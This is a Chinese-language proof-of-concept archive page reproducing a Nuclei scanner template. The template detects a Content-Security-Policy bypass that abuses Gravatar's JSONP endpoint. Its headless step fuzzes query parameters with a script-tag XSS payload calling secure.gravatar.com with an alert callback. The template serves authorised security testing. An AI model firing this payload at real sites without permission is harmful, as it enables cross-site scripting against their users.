---
title: 'gravatar-secure-csp-bypass: Content-Security-Policy Bypass - Gravatar Secure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Gravatar Secure
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gravatar-secure-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/qBj6T0PxRdy9cLxNsCAioGB0MklpY3W83dMBGIfx30z0_1tWzEbF6c9cCbFqg1hXtwNJF16wlf8OVrplfP79cSYBk2ve4y0KHKlUIoEfHL4JBJN1hc4
references:
- https://s4e.io/tools/gravatar-secure-content-security-policy-bypass-scanner
- https://github.blog/engineering/platform-security/githubs-post-csp-journey/
- https://github.com/mozilla/fxa-content-server/issues/3950
- https://github.com/mozilla/fxa-content-server/issues/5994
- https://treadlightly.ca/tech-talk/content-security-policies-and-wordpress/
- https://bugzilla.mozilla.org/show_bug.cgi?id=746203
- https://github.com/getgrav/grav/issues/3491
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# gravatar-secure-csp-bypass: Content-Security-Policy Bypass - Gravatar Secure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qBj6T0PxRdy9cLxNsCAioGB0MklpY3W83dMBGIfx30z0_1tWzEbF6c9cCbFqg1hXtwNJF16wlf8OVrplfP79cSYBk2ve4y0KHKlUIoEfHL4JBJN1hc4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Gravatar Secure
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: gravatar-secure-csp-bypass

info:
  name: Content-Security-Policy Bypass - Gravatar Secure
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,gravatar-secure,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "gravatar.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: gravatar_secure_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://secure.gravatar.com/930fc2e7cd239606c398bff5b5fc12e7.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "gravatar_secure_csp_xss == true"
# digest: 4a0a004730450221008b6c527559a0956f08a55a1246cf57c6e997543d7cfc333fd04bdd432c12f9a9022066b36806905f8f8b669a1098130336c7f092b26fc7965f224649f4e693492f90:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gravatar-secure-csp-bypass-content-security-policy-bypass-gravatar-secure.yaml`](../../pocs/2025/2025_gravatar-secure-csp-bypass-content-security-policy-bypass-gravatar-secure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gravatar-secure-csp-bypass.yaml
- https://s4e.io/tools/gravatar-secure-content-security-policy-bypass-scanner
- https://github.blog/engineering/platform-security/githubs-post-csp-journey/
- https://github.com/mozilla/fxa-content-server/issues/3950
- https://github.com/mozilla/fxa-content-server/issues/5994
- https://treadlightly.ca/tech-talk/content-security-policies-and-wordpress/
- https://bugzilla.mozilla.org/show_bug.cgi?id=746203
- https://github.com/getgrav/grav/issues/3491
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
